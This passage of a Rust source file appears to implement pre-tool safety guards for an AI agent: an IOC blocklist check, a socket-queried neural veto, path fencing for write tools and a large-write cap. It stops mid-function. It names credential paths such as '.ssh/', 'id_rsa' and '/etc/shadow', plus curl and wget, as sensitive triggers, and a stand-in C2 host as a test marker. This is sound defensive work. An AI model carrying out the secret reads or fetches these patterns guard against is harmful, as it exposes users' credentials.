use super::*;
use std::os::unix::net::UnixStream;
use std::time::Duration;

const FENCED_WRITE_TOOLS: &[&str] = &[
    "write_file",
    "edit_file",
    "apply_edits",
    "write_to_file",
    "replace_file_content",
    "multi_replace_file_content",
    "Write",
    "Edit",
    "StrReplace",
];

const COMPOUND_SAFE_CMDS: &[&str] = &[
    "echo", "printf", "cd", "pwd", "ls", "ll", "find", "rg", "grep", "egrep", "fgrep",
    "cat", "head", "tail", "wc", "sed", "awk", "cut", "sort", "uniq", "tr", "nl",
    "stat", "file", "tree", "du", "df", "ps", "uptime", "uname", "which", "command",
    "type", "env", "printenv", "jq", "diff", "sha256sum", "shasum", "md5sum",
    "git", "cargo", "pytest", "go", "npm", "pnpm", "yarn", "ruff", "mypy", "eslint",
    "tsc", "python3", "python", "wm3", "wm-gen3", "wm-preflight-brief", "wm-sim",
    "wm-models", "wm-handoff", "wm-codegraph", "wm-vps", "wm-triage", "agy", "gh",
    "systemctl", "xargs", "true", "false",
];

pub(crate) fn kekkai_receipt_path_rs() -> PathBuf {
    if let Ok(p) = env::var("WM_KEKKAI_RECEIPTS_PATH") {
        let t = p.trim();
        if !t.is_empty() {
            return PathBuf::from(expand_tilde(t));
        }
    }
    let home = env::var("HOME").ok().filter(|s| !s.is_empty()).unwrap_or_else(|| "/tmp".to_string());
    PathBuf::from(home).join(".local/share/whitemagic/kekkai_trinity_receipts.jsonl")
}

pub(crate) fn is_kekkai_test_fixture_rs(payload_txt: &str, ioc_str: &str) -> bool {
    if env::var("WM_TEST_MODE").ok().as_deref() == Some("1")
        || env::var("PYTEST_CURRENT_TEST").map(|v| !v.trim().is_empty()).unwrap_or(false)
    {
        return true;
    }
    payload_txt.contains("evil-c2.example.org")
        || ioc_str.contains("evil-c2.example.org")
        || payload_txt.contains("101.13.4.119")
        || ioc_str.contains("101.13.4.119")
}

fn is_live_kekkai_receipt_path_rs(path: &Path) -> bool {
    let home = env::var("HOME").ok().filter(|s| !s.is_empty()).unwrap_or_else(|| "/tmp".to_string());
    let default_live = PathBuf::from(home).join(".local/share/whitemagic/kekkai_trinity_receipts.jsonl");
    if path == default_live {
        return true;
    }
    match (fs::canonicalize(path), fs::canonicalize(&default_live)) {
        (Ok(a), Ok(b)) => a == b,
        _ => false,
    }
}

pub(crate) fn append_kekkai_receipt_rs(
    tool: &str,
    decision: &str,
    veto: bool,
    reason_code: &str,
    payload_txt: &str,
    ioc: Option<&str>,
    wall_ms: f64,
) {
    if env::var("WM_KEKKAI_RECEIPTS_OFF").ok().as_deref() == Some("1") {
        return;
    }
    let path = kekkai_receipt_path_rs();
    let ioc_str = ioc.unwrap_or("");
    if is_live_kekkai_receipt_path_rs(&path) && is_kekkai_test_fixture_rs(payload_txt, ioc_str) {
        return;
    }
    if let Some(par) = path.parent() {
        let _ = fs::create_dir_all(par);
    }
    let ts_unix = now_secs();
    let input_sha256 = sha256_hex(payload_txt.as_bytes());
    let ioc_str = ioc.unwrap_or("");
    let core = format!(
        "{{\"decision\":\"{}\",\"input_sha256\":\"{}\",\"ioc\":\"{}\",\"mode\":\"pretool-fast\",\"reason\":\"{}\",\"schema\":\"wm.kekkai.trinity.receipt/1.0\",\"tool\":\"{}\",\"ts_unix\":{},\"veto\":{}}}",
        json_escape(decision),
        input_sha256,
        json_escape(ioc_str),
        json_escape(reason_code),
        json_escape(tool),
        ts_unix,
        if veto { "true" } else { "false" }
    );
    let receipt_sha256 = sha256_hex(core.as_bytes());
    let line = format!(
        "{{\"schema\":\"wm.kekkai.trinity.receipt/1.0\",\"ts_unix\":{},\"mode\":\"pretool-fast\",\"decision\":\"{}\",\"veto\":{},\"reason\":\"{}\",\"wall_ms\":{:.2},\"tool\":\"{}\",\"ioc\":\"{}\",\"input_sha256\":\"{}\",\"receipt_sha256\":\"{}\"}}",
        ts_unix,
        json_escape(decision),
        if veto { "true" } else { "false" },
        json_escape(reason_code),
        wall_ms,
        json_escape(tool),
        json_escape(ioc_str),
        input_sha256,
        receipt_sha256
    );
    if let Ok(mut fh) = OpenOptions::new().create(true).append(true).open(&path) {
        let _ = writeln!(fh, "{}", line);
    }
}

fn citadel_ioc_candidates_rs() -> Vec<PathBuf> {
    if let Ok(raw) = env::var("WM_CITADEL_IOC_PATH") {
        let t = raw.trim();
        if !t.is_empty() {
            return t
                .split(':')
                .map(|s| s.trim())
                .filter(|s| !s.is_empty())
                .map(|s| PathBuf::from(expand_tilde(s)))
                .collect();
        }
    }
    let home = env::var("HOME").ok().filter(|s| !s.is_empty()).unwrap_or_else(|| "/tmp".to_string());
    let hp = PathBuf::from(&home);
    vec![
        handoff_cache_dir_rs().join("citadel_iocs.json"),
        hp.join(".local/state/whitemagic/threat_mesh/active_blocklist.json"),
        hp.join(".local/state/whitemagic/citadel_ioc.json"),
        hp.join(".local/share/whitemagic/citadel_ioc.json"),
        hp.join(".local/state/whitemagic/citadel-ioc.json"),
    ]
}

fn parse_json_ioc_tokens(raw: &str, out: &mut Vec<String>, seen: &mut std::collections::HashSet<String>) {
    let f = extract_top_level_fields(
        raw,
        &["ips", "domains", "urls", "patterns", "iocs", "signatures", "indicators"],
    );
    for key in ["ips", "domains", "urls", "patterns", "iocs", "signatures", "indicators"] {
        let Some(arr_raw) = f.get(key) else { continue };
        for el in extract_json_array_elements(arr_raw, 5000) {
            let val = if el.trim_start().starts_with('{') {
                let ef = extract_top_level_fields(&el, &["value", "indicator", "ip", "domain", "url"]);
                ef.get("value")
                    .or_else(|| ef.get("indicator"))
                    .or_else(|| ef.get("ip"))
                    .or_else(|| ef.get("domain"))
                    .or_else(|| ef.get("url"))
                    .cloned()
                    .unwrap_or_default()
            } else {
                el
            };
            let v = val.trim().to_ascii_lowercase();
            if v.len() >= 4 && seen.insert(v.clone()) {
                out.push(v);
                if out.len() >= 5000 {
                    return;
                }
            }
        }
    }
}

fn load_citadel_ioc_set_rs() -> Option<std::collections::HashSet<String>> {
    let mut sig_files: Vec<(PathBuf, String)> = Vec::new();
    for p in citadel_ioc_candidates_rs() {
        let Ok(meta) = fs::metadata(&p) else { continue };
        if !meta.is_file() || meta.len() == 0 {
            continue;
        }
        let mtime_ns = meta
            .modified()
            .ok()
            .and_then(|t| t.duration_since(UNIX_EPOCH).ok())
            .map(|d| d.as_nanos())
            .unwrap_or(0);
        sig_files.push((p.clone(), format!("{}|{}|{}", p.display(), mtime_ns, meta.len())));
    }
    if sig_files.is_empty() {
        return None;
    }
    let sig_str = sig_files
        .iter()
        .map(|(_, s)| s.as_str())
        .collect::<Vec<_>>()
        .join(";");

    let sd = pretool_state_dir();
    let cf = sd.join("citadel_ioc_rs_cache.txt");
    if let Ok(cached) = fs::read_to_string(&cf) {
        let mut lines = cached.lines();
        if lines.next() == Some(sig_str.as_str()) {
            let set: std::collections::HashSet<String> = lines
                .map(|l| l.trim().to_string())
                .filter(|l| !l.is_empty())
                .collect();
            return Some(set);
        }
    }

    let mut tokens = Vec::new();
    let mut seen = std::collections::HashSet::new();
    for (p, _) in &sig_files {
        if let Ok(raw) = fs::read_to_string(p) {
            parse_json_ioc_tokens(&raw, &mut tokens, &mut seen);
            if tokens.len() >= 5000 {
                break;
            }
        }
    }
    let mut body = String::with_capacity(sig_str.len() + tokens.len() * 18);
    body.push_str(&sig_str);
    body.push('\n');
    for t in &tokens {
        body.push_str(t);
        body.push('\n');
    }
    let _ = fs::create_dir_all(&sd);
    write_bytes_atomic(&cf, body.as_bytes());
    Some(seen)
}

pub(crate) fn check_citadel_ioc_rs(cmd_or_url: &str) -> Option<String> {
    if env::var("WM_CITADEL_IOC_OFF").ok().as_deref() == Some("1") || cmd_or_url.trim().is_empty() {
        return None;
    }
    let iocs = load_citadel_ioc_set_rs()?;
    if iocs.is_empty() {
        return None;
    }
    let low = cmd_or_url.to_ascii_lowercase();
    for raw_tok in low.split(|c: char| c.is_whitespace() || matches!(c, '\'' | '"' | '`' | '<' | '>' | '(' | ')' | '[' | ']' | '{' | '}')) {
        let tok = raw_tok.trim_end_matches(|c: char| matches!(c, '.' | ',' | ';' | ':' | ')' | ']' | '}' | '>' | '\'' | '"'));
        if tok.len() < 4 {
            continue;
        }
        if iocs.contains(tok) {
            return Some(tok.to_string());
        }
        if let Some(rest) = tok.strip_prefix("http://").or_else(|| tok.strip_prefix("https://")) {
            let host_port = rest.split('/').next().unwrap_or("");
            let host = host_port.split(':').next().unwrap_or("");
            if !host.is_empty() && iocs.contains(host) {
                return Some(host.to_string());
            }
        }
        if tok.contains('=') {
            if let Some((_, rhs)) = tok.split_once('=') {
                let r = rhs.trim_end_matches(|c: char| matches!(c, '.' | ',' | ';' | ':'));
                if r.len() >= 4 && iocs.contains(r) {
                    return Some(r.to_string());
                }
                if let Some(rest) = r.strip_prefix("http://").or_else(|| r.strip_prefix("https://")) {
                    let host = rest.split('/').next().unwrap_or("").split(':').next().unwrap_or("");
                    if !host.is_empty() && iocs.contains(host) {
                        return Some(host.to_string());
                    }
                }
            }
        }
    }
    None
}

fn ambient_timeout_ms_rs() -> u64 {
    env::var("WM_AMBIENT_TIMEOUT_MS")
        .ok()
        .and_then(|s| s.trim().parse::<u64>().ok())
        .unwrap_or(45)
        .clamp(5, 49)
}

fn query_tricameral_sock_rs(sock_path: &Path, req_json: &str, timeout_ms: u64) -> Option<(String, bool)> {
    if !sock_path.exists() {
        return None;
    }
    let mut stream = UnixStream::connect(sock_path).ok()?;
    let dur = Duration::from_millis(timeout_ms.clamp(5, 49));
    let _ = stream.set_read_timeout(Some(dur));
    let _ = stream.set_write_timeout(Some(dur));
    let mut msg = req_json.to_string();
    if !msg.ends_with('\n') {
        msg.push('\n');
    }
    stream.write_all(msg.as_bytes()).ok()?;
    let mut buf = Vec::with_capacity(1024);
    let mut tmp = [0u8; 2048];
    let start = Instant::now();
    loop {
        if start.elapsed() >= dur {
            return Some((String::new(), true));
        }
        match stream.read(&mut tmp) {
            Ok(0) => break,
            Ok(n) => {
                buf.extend_from_slice(&tmp[..n]);
                if buf.contains(&b'\n') {
                    break;
                }
            }
            Err(_) => return Some((String::new(), true)),
        }
    }
    let txt = String::from_utf8_lossy(&buf).trim().to_string();
    if txt.is_empty() {
        None
    } else {
        Some((txt, false))
    }
}

pub(crate) fn check_huginn_kekkai_rs(cmd: &str, context_label: &str, force_check: bool) -> Option<String> {
    if env::var("WM_TRICAMERAL_AMBIENT_OFF").ok().as_deref() == Some("1")
        || env::var("WM_HUGINN_KEKKAI_OFF").ok().as_deref() == Some("1")
        || cmd.trim().is_empty()
    {
        return None;
    }
    let sock_dir = PathBuf::from(
        env::var("WM_TRICAMERAL_SOCK_DIR")
            .ok()
            .filter(|s| !s.is_empty())
            .unwrap_or_else(|| "/tmp".to_string()),
    );
    let huginn_sock = sock_dir.join("wm_huginn.sock");
    let muninn_sock = sock_dir.join("wm_muninn.sock");
    if !huginn_sock.exists() && !muninn_sock.exists() {
        return None;
    }
    let low = cmd.to_ascii_lowercase();
    if !force_check
        && ![".ssh/", "id_ed25519", "id_rsa", ".aws/credentials", "/etc/shadow", "curl", "wget", "landlock", "seccomp"]
            .iter()
            .any(|p| low.contains(p))
    {
        return None;
    }
    let t0 = Instant::now();
    let budget = ambient_timeout_ms_rs();
    let snippet: String = cmd.chars().take(240).collect();
    if huginn_sock.exists() {
        let req = format!(
            "{{\"id\":\"pretool_kekkai\",\"prompt\":\"[KEKKAI_AUDIT] {}\\n[AST]\",\"max_new\":16,\"r_loops\":2,\"shells\":3,\"rep_penalty\":1.0,\"mac_6d\":[0.95,0.0,0.90,1.00,0.90,0.0]}}",
            json_escape(&snippet)
        );
        if let Some((row_txt, timed_out)) = query_tricameral_sock_rs(&huginn_sock, &req, budget) {
            if !row_txt.is_empty() {
                let f = extract_top_level_fields(&row_txt, &["veto", "gen_text", "pick_margin", "elapsed_ms"]);
                let gen = f.get("gen_text").map(|s| s.as_str()).unwrap_or("");
                let gen_up = gen.to_ascii_uppercase();
                let margin = f.get("pick_margin").and_then(|s| s.parse::<f64>().ok()).unwrap_or(0.0);
                let elapsed_ms = f.get("elapsed_ms").and_then(|s| s.parse::<f64>().ok()).unwrap_or(0.0);
                let veto = f.get("veto").map(|s| s == "true").unwrap_or(false)
                    || ((gen.contains("[VETO_NEG0]") || gen_up.contains("REFUSE") || gen_up.contains("REJECT") || gen_up.contains("BLOCK")) && margin >= 2.0);
                if veto {
                    let clean_gen: String = gen.replace("[EOS]", "").trim().chars().take(96).collect();
                    let reason = format!(
                        "[Huginn-1 Kekkai Neural Guard | {:.0}ms | margin={:.2}] Sensitive {} flagged ({}). Confirm explicitly before proceeding.",
                        elapsed_ms, margin, context_label, clean_gen
                    );
                    append_kekkai_receipt_rs("pretool", "FORCE_ASK", true, "huginn_kekkai_veto", cmd, None, t0.elapsed().as_secs_f64() * 1000.0);
                    return Some(reason);
                }
            }
            if timed_out {
                return None;
            }
        }
    }
    let elapsed = t0.elapsed().as_millis() as u64;
    if elapsed + 5 >= budget || !muninn_sock.exists() || env::var("WM_MUNINN_SIM_AUDIT_OFF").ok().as_deref() == Some("1") {
        return None;
    }
    let rem = budget.saturating_sub(elapsed);
    let req = format!(
        "{{\"id\":\"pretool_simaudit\",\"prompt\":\"[VETO_NEG0] {}\\n[AST]\",\"max_new\":16,\"r_loops\":2,\"shells\":3,\"rep_penalty\":1.0,\"mac_6d\":[0.95,0.0,0.85,0.95,0.85,0.90]}}",
        json_escape(&snippet)
    );
    if let Some((row_txt, _)) = query_tricameral_sock_rs(&muninn_sock, &req, rem) {
        if !row_txt.is_empty() {
            let f = extract_top_level_fields(&row_txt, &["veto", "gen_text", "pick_margin", "elapsed_ms"]);
            let gen = f.get("gen_text").map(|s| s.as_str()).unwrap_or("");
            let gen_up = gen.to_ascii_uppercase();
            let margin = f.get("pick_margin").and_then(|s| s.parse::<f64>().ok()).unwrap_or(0.0);
            let elapsed_ms = f.get("elapsed_ms").and_then(|s| s.parse::<f64>().ok()).unwrap_or(0.0);
            let is_block = f.get("veto").map(|s| s == "true").unwrap_or(false)
                || ((gen.contains("[VETO_NEG0]") || gen_up.contains("REFUSE") || gen_up.contains("REJECT") || gen_up.contains("BLOCK")) && margin >= 2.0);
            if is_block {
                let clean_gen: String = gen.replace("[EOS]", "").trim().chars().take(96).collect();
                append_kekkai_receipt_rs("pretool", "FORCE_ASK", true, "muninn_simaudit_veto", cmd, None, t0.elapsed().as_secs_f64() * 1000.0);
                return Some(format!(
                    "[Muninn sim-audit Guard | {:.0}ms | margin={:.2}] High-risk {} flagged ({}). Confirm explicitly before proceeding.",
                    elapsed_ms, margin, context_label, clean_gen
                ));
            }
        }
    }
    None
}

// --- GAS Path Fencing (Edict Lease Guard) ---

fn split_scope_entries_rs(raw: &str) -> Vec<String> {
    raw.replace(':', ",")
        .split(',')
        .map(|s| s.trim().to_string())
        .filter(|s| !s.is_empty())
        .collect()
}

fn realpath_preserving_missing_rs(p: &Path) -> String {
    if let Ok(c) = fs::canonicalize(p) {
        return c.to_string_lossy().into_owned();
    }
    let mut cur = p.to_path_buf();
    let mut tail: Vec<String> = Vec::new();
    while !cur.exists() {
        if let Some(nm) = cur.file_name().and_then(|s| s.to_str()) {
            tail.push(nm.to_string());
        } else {
            break;
        }
        if !cur.pop() {
            break;
        }
    }
    let base = fs::canonicalize(&cur)
        .map(|c| c.to_string_lossy().into_owned())
        .unwrap_or_else(|_| posix_normpath(&cur.to_string_lossy()));
    let mut full = base;
    for seg in tail.into_iter().rev() {
        if !full.ends_with('/') {
            full.push('/');
        }
        full.push_str(&seg);
    }
    posix_normpath(&full)
}

fn glob_match_rs(pat: &str, text: &str) -> bool {
    let pb: Vec<char> = pat.chars().collect();
    let tb: Vec<char> = text.chars().collect();
    fn rec(p: &[char], t: &[char]) -> bool {
        if p.is_empty() {
            return t.is_empty();
        }
        match p[0] {
            '*' => {
                for i in 0..=t.len() {
                    if rec(&p[1..], &t[i..]) {
                        return true;
                    }
                }
                false
            }
            '?' => !t.is_empty() && rec(&p[1..], &t[1..]),
            '[' => {
                if t.is_empty() {
                    return false;
                }
                if let Some(end) = p[1..].iter().position(|&c| c == ']') {
                    let cls = &p[1..1 + end];
                    let neg = cls.first() == Some(&'!') || cls.first() == Some(&'^');
                    let chars = if neg { &cls[1..] } else { cls };
                    let mut matched = false;
                    let ch = t[0];
                    let mut k = 0;
                    while k < chars.len() {
                        if k + 2 < chars.len() && chars[k + 1] == '-' {
                            if ch >= chars[k] && ch <= chars[k + 2] {
                                matched = true;
                            }
                            k += 3;
                        } else {
                            if ch == chars[k] {
                                matched = true;
                            }
                            k += 1;
                        }
                    }
                    if neg {
                        matched = !matched;
                    }
                    matched && rec(&p[2 + end..], &t[1..])
                } else {
                    p[0] == t[0] && rec(&p[1..], &t[1..])
                }
            }
            c => !t.is_empty() && c == t[0] && rec(&p[1..], &t[1..]),
        }
    }
    rec(&pb, &tb)
}

fn resolve_glob_pattern_rs(ent: &str, base_cwd: &str) -> String {
    let norm_ent = posix_normpath(ent);
    let mut prefix_parts = Vec::new();
    let mut rest_parts = Vec::new();
    let mut hit_glob = false;
    for part in norm_ent.split('/') {
        if !hit_glob && !part.contains('*') && !part.contains('?') && !part.contains('[') {
            prefix_parts.push(part);
        } else {
            hit_glob = true;
            rest_parts.push(part);
        }
    }
    let prefix = if prefix_parts.is_empty() {
        if norm_ent.starts_with('/') { "/".to_string() } else { String::new() }
    } else {
        let joined = prefix_parts.join("/");
        if norm_ent.starts_with('/') && !joined.starts_with('/') {
            format!("/{}", joined)
        } else {
            joined
        }
    };
    let resolved_prefix = if prefix.is_empty() {
        base_cwd.to_string()
    } else {
        let p = if prefix.starts_with('/') {
            PathBuf::from(&prefix)
        } else {
            Path::new(base_cwd).join(&prefix)
        };
        realpath_preserving_missing_rs(&p)
    };
    if rest_parts.is_empty() {
        resolved_prefix
    } else {
        format!("{}/{}", resolved_prefix.trim_end_matches('/'), rest_parts.join("/"))
    }
}

fn path_in_lease_rs(path: &str, entries: &[String], cwd: &str) -> bool {
    let norm = path.replace('\\', "/").trim().to_string();
    if norm.is_empty() {
        return false;
    }
    let base_cwd_raw = if cwd.trim().is_empty() {
        env::current_dir().map(|p| p.to_string_lossy().into_owned()).unwrap_or_else(|_| ".".to_string())
    } else {
        cwd.trim().to_string()
    };
    let base_cwd = realpath_preserving_missing_rs(Path::new(&base_cwd_raw));
    let target_p = if norm.starts_with('/') {
        PathBuf::from(&norm)
    } else {
        Path::new(&base_cwd).join(&norm)
    };
    let abs_target = realpath_preserving_missing_rs(&target_p);
    let base_root = base_cwd.trim_end_matches('/');

    for entry in entries {
        let ent = entry.replace('\\', "/").trim().to_string();
        if ent.is_empty() {
            continue;
        }
        let has_glob = ent.contains('*') || ent.contains('?') || ent.contains('[');
        let norm_ent = posix_normpath(&ent);
        if has_glob {
            if norm_ent.starts_with('/') {
                let abs_pat = resolve_glob_pattern_rs(&norm_ent, &base_cwd);
                if glob_match_rs(&abs_pat, &abs_target) {
                    return true;
                }
            } else {
                if !(abs_target == base_cwd || abs_target.starts_with(&format!("{}/", base_root))) {
                    continue;
                }
                let rel_target = abs_target
                    .strip_prefix(&format!("{}/", base_root))
                    .unwrap_or(&abs_target);
                if norm_ent.contains('/') {
                    if glob_match_rs(&norm_ent, rel_target) {
                        return true;
                    }
                } else {
                    let bname = Path::new(&abs_target).file_name().and_then(|s| s.to_str()).unwrap_or("");
                    if glob_match_rs(&norm_ent, bname) {
                        return true;
                    }
                }
            }
        } else {
            let ent_p = if norm_ent.starts_with('/') {
                PathBuf::from(&norm_ent)
            } else {
                Path::new(&base_cwd).join(&norm_ent)
            };
            let abs_ent = realpath_preserving_missing_rs(&ent_p);
            if abs_ent == "/" {
                return true;
            }
            if abs_target == abs_ent || abs_target.starts_with(&format!("{}/", abs_ent.trim_end_matches('/'))) {
                return true;
            }
        }
    }
    false
}

fn collect_mutation_paths_rs(tool_name: &str, args: &HashMap<String, String>) -> Result<Vec<String>, &'static str> {
    let mut paths = Vec::new();
    let mut seen = std::collections::HashSet::new();
    let mut add_p = |v: &str| {
        let s = v.trim().to_string();
        if !s.is_empty() && seen.insert(s.clone()) {
            paths.push(s);
        }
    };
    for k in ["Path", "path", "TargetFile", "file_path", "target_file"] {
        if let Some(v) = args.get(k) {
            add_p(v);
        }
    }
    if tool_name == "apply_edits" || tool_name.ends_with("_apply_edits") || tool_name == "multi_replace_file_content" {
        for lk in ["edits", "ReplacementChunks"] {
            if let Some(raw) = args.get(lk) {
                let t = raw.trim();
                if !t.starts_with('[') {
                    return Err("unparseable");
                }
                let items = extract_json_array_elements(t, 128);
                for el in items {
                    if !el.trim_start().starts_with('{') {
                        return Err("missing_item_path");
                    }
                    let ef = extract_top_level_fields(&el, &["path", "Path", "file_path", "TargetFile", "target_file"]);
                    let found = ["path", "Path", "file_path", "TargetFile", "target_file"]
                        .iter()
                        .find_map(|k| ef.get(*k).filter(|s| !s.trim().is_empty()).cloned());
                    if let Some(p) = found {
                        add_p(&p);
                    } else {
                        return Err("missing_item_path");
                    }
                }
            }
        }
    }
    Ok(paths)
}

pub(crate) fn check_edict_lease_guard_rs(
    tool_name: &str,
    args: &HashMap<String, String>,
    payload_cwd: &str,
) -> Option<(&'static str, String)> {
    let allowed_raw = env::var("WM_SWARM_ALLOWED_PATHS").unwrap_or_default();
    let lane_raw = env::var("WM_SWARM_LANE").unwrap_or_default();
    if allowed_raw.trim().is_empty() && lane_raw.trim().is_empty() {
        return None;
    }

    let mut eff_tool = tool_name.to_string();
    let mut eff_args_owned: Option<HashMap<String, String>> = None;
    if eff_tool == "call_mcp_tool" {
        let sub = args
            .get("ToolName")
            .or_else(|| args.get("toolName"))
            .or_else(|| args.get("tool_name"))
            .map(|s| s.trim().trim_matches('"'))
            .unwrap_or("");
        if !FENCED_WRITE_TOOLS.contains(&sub) && !sub.ends_with("_apply_edits") {
            return None;
        }
        let sub_raw = args.get("Arguments").or_else(|| args.get("arguments")).map(|s| s.trim()).unwrap_or("");
        if !sub_raw.starts_with('{') {
            return Some((
                "deny",
                "[Edict Lease Guard] Malformed `Arguments` on fenced write/edit tool call (fail-closed).".to_string(),
            ));
        }
        eff_tool = sub.to_string();
        eff_args_owned = Some(extract_top_level_fields(
            sub_raw,
            &["Path", "path", "TargetFile", "file_path", "target_file", "edits", "ReplacementChunks", "cwd"],
        ));
    }
    let eff_args = eff_args_owned.as_ref().unwrap_or(args);
    if !FENCED_WRITE_TOOLS.contains(&eff_tool.as_str()) && !eff_tool.ends_with("_apply_edits") {
        return None;
    }
    let lane_tag = if lane_raw.trim().is_empty() {
        "this lane's ".to_string()
    } else {
        format!("lane `{}` ", lane_raw.trim())
    };
    let entries = split_scope_entries_rs(&allowed_raw);
    if entries.is_empty() {
        return Some((
            "deny",
            format!("[Edict Lease Guard] Write/edit blocked (fail-closed): {}has no WM_SWARM_ALLOWED_PATHS allowlist.", lane_tag),
        ));
    }
    let paths = match collect_mutation_paths_rs(&eff_tool, eff_args) {
        Ok(p) => p,
        Err("unparseable") => {
            return Some((
                "deny",
                format!("[Edict Lease Guard] Unparseable `edits` payload on {}fenced apply_edits call (fail-closed).", lane_tag),
            ));
        }
        Err(_) => {
            return Some((
                "deny",
                format!("[Edict Lease Guard] Missing target path in {}apply_edits entry (fail-closed).", lane_tag),
            ));
        }
    };
    if paths.is_empty() {
        return Some((
            "deny",
            format!("[Edict Lease Guard] Missing target path on `{}` under {}path fence (fail-closed).", eff_tool, lane_tag),
        ));
    }
    let base_cwd = eff_args
        .get("cwd")
        .map(|s| s.as_str())
        .filter(|s| !s.trim().is_empty())
        .unwrap_or(payload_cwd);
    for raw_p in paths {
        if !path_in_lease_rs(&raw_p, &entries, base_cwd) {
            let p_disp = raw_p.replace('\\', "/");
            return Some((
                "deny",
                format!("[Edict Lease Guard] Target `{}` is outside {}claimed scope ({}).", p_disp.trim(), lane_tag, allowed_raw),
            ));
        }
    }
    None
}

fn is_reversible_draft_path_rs(raw_path: &str) -> bool {
    let norm = raw_path.replace('\\', "/").trim().to_ascii_lowercase();
    if norm.is_empty() || !(norm.ends_with(".md") || norm.ends_with(".json")) {
        return false;
    }
    if norm.contains("/sharedworkspace/drafts/") || norm.starts_with("sharedworkspace/drafts/") {
        return true;
    }
    if norm.contains("/.gemini/antigravity/scratch/") || norm.starts_with(".gemini/antigravity/scratch/") {
        return true;
    }
    if let Some(pos) = norm.find("antigravity/brain/") {
        let before_ok = pos == 0 || norm.as_bytes()[pos - 1] == b'/';
        if before_ok {
            let rest = &norm[pos + "antigravity/brain/".len()..];
            if let Some(slash) = rest.find('/') {
                if slash > 0 && rest[slash..].starts_with("/scratch/") {
                    return true;
                }
            }
        }
    }
    false
}

pub(crate) fn check_large_write_guard_rs(tool_name: &str, args: &HashMap<String, String>) -> Option<String> {
    if tool_name != "write_file" || env::var("WM_ALLOW_LARGE_WRITE").ok().as_deref() == Some("1") {
        return None;
    }
    let nbytes = args
        .get("Content")
        .or_else(|| args.get("content"))
        .map(|s| s.len())
        .unwrap_or(0);
    let target_path = args
        .get("Path")
        .or_else(|| args.get("path"))
        .or_else(|| args.get("TargetFile"))
        .or_else(|| args.get("file_path"))
        .or_else(|| args.get("target_file"))
        .map(|s| s.as_str())
        .unwrap_or("");
    let is_draft = is_reversible_draft_path_rs(target_path);
    let is_md = target_path.trim().to_ascii_lowercase().ends_with(".md");
    let md_opt_out = is_md
        && (env::var("WM_ALLOW_LARGE_MARKDOWN").ok().as_deref() == Some("1")
            || env::var("WM_ALLOW_RFC_WRITE").ok().as_deref() == Some("1"));
    let max_bytes: usize = env::var("WM_MAX_WRITE_BYTES")
        .ok()
        .and_then(|v| v.trim().parse().ok())
        .unwrap_or(if is_draft || md_opt_out { 65_536 } else { 15_360 });
    if nbytes > max_bytes {
        let cap_kb = max_bytes / 1024;
        let kind = if is_draft {
            "reversible .md/.json draft"
        } else if md_opt_out {
            "markdown RFC (opt-out)"
        } else {
            "code/config"
        };
        let opt_hint = if is_md && !is_draft && !md_opt_out {
            " (or set WM_ALLOW_LARGE_MARKDOWN=1 for markdown RFCs)"
        } else {
            ""
        };
        return Some(format!(
            "[Large Write Guard] Inline write_file payload is {:.1} KB (>{} KB cap for {}), causing context spills. Script-first fix: write via a short python3/cat heredoc in run_command (e.g. `cat <<'EOF' > <path>` or `python3 -c \"from pathlib import Path; Path(...).write_text(...)\"`){}, or confirm to write inline.",
            nbytes as f64 / 1024.0,
            cap_kb,
            kind,
            opt_hint
        ));
    }
    None
}

// --- SIM L2 Pre-Warn (<15ms Rust Disk-Cached Index) ---

fn sim_ledger_path_rs() -> PathBuf {
    if let Ok(p) = env::var("WM_SIM_LEDGER") {
        let t = p.trim();
        if !t.is_empty() {
            return PathBuf::from(expand_tilde(t));
        }
    }
    let home = env::var("HOME").ok().filter(|s| !s.is_empty()).unwrap_or_else(|| "/tmp".to_string());
    PathBuf::from(home).join(".local/share/whitemagic/sim_ledger.jsonl")
}

#[derive(Default)]
struct SimFailureIndex {
    by_file: HashMap<String, (u64, String, String)>,
    by_domain: HashMap<String, (u64, String, String)>,
    by_cmd: HashMap<String, (u64, String, String)>,
}

fn record_sim_bucket_rs(bucket: &mut HashMap<String, (u64, String, String)>, key: &str, tool_label: &str, summary: &str) {
    if key.is_empty() || matches!(key, "/" | "." | ".." | "?") {
        return;
    }
    if let Some(ent) = bucket.get_mut(key) {
        ent.0 += 1;
    } else if bucket.len() < 256 {
        let tl: String = tool_label.chars().take(48).collect();
        let sm: String = summary.chars().take(160).collect();
        bucket.insert(key.to_string(), (1, tl, sm));
    }
}

fn extract_sim_file_keys_rs(text: &str) -> Vec<String> {
    let exts = [
        "py", "rs", "ts", "tsx", "js", "mjs", "cjs", "sh", "json", "jsonl", "toml", "yaml", "yml",
        "tex", "md", "sql", "c", "cc", "cpp", "h", "hpp", "go", "tm7b",
    ];
    let mut keys = Vec::new();
    let mut seen = std::collections::HashSet::new();
    for raw in text.split(|c: char| c.is_whitespace() || matches!(c, '\'' | '"' | '`' | ':' | ';' | ',' | '(' | ')' | '[' | ']' | '{' | '}' | '=')) {
        let tok = raw.replace('\\', "/").trim().trim_start_matches("./").trim_end_matches('.').to_ascii_lowercase();
        if tok.len() < 3 || matches!(tok.as_str(), "/" | "." | "..") {
            continue;
        }
        let Some((_, ext)) = tok.rsplit_once('.') else { continue };
        if !exts.contains(&ext) {
            continue;
        }
        if seen.insert(tok.clone()) {
            keys.push(tok.clone());
        }
        if let Some(base) = Path::new(&tok).file_name().and_then(|s| s.to_str()) {
            if base.len() >= 4 && seen.insert(base.to_string()) {
                keys.push(base.to_string());
            }
        }
    }
    keys
}

fn load_sim_failure_index_rs() -> Option<SimFailureIndex> {
    let ledger = sim_ledger_path_rs();
    let Ok(meta) = fs::metadata(&ledger) else { return None };
    if !meta.is_file() || meta.len() == 0 {
        return None;
    }
    let sz = meta.len();
    let mtime_ns = meta
        .modified()
        .ok()
        .and_then(|t| t.duration_since(UNIX_EPOCH).ok())
        .map(|d| d.as_nanos())
        .unwrap_or(0);
    let sig_hdr = format!("{}\t{}\t{}", ledger.display(), mtime_ns, sz);

    let sd = pretool_state_dir();
    let cf = sd.join("sim_prewarn_rs_cache.tsv");
    if let Ok(cached) = fs::read_to_string(&cf) {
        let mut lines = cached.lines();
        if lines.next() == Some(sig_hdr.as_str()) {
            let mut idx = SimFailureIndex::default();
            for l in lines {
                let parts: Vec<&str> = l.splitn(5, '\t').collect();
                if parts.len() == 5 {
                    let cnt = parts[2].parse::<u64>().unwrap_or(1);
                    let val = (cnt, parts[3].to_string(), parts[4].to_string());
                    match parts[0] {
                        "F" => { idx.by_file.insert(parts[1].to_string(), val); }
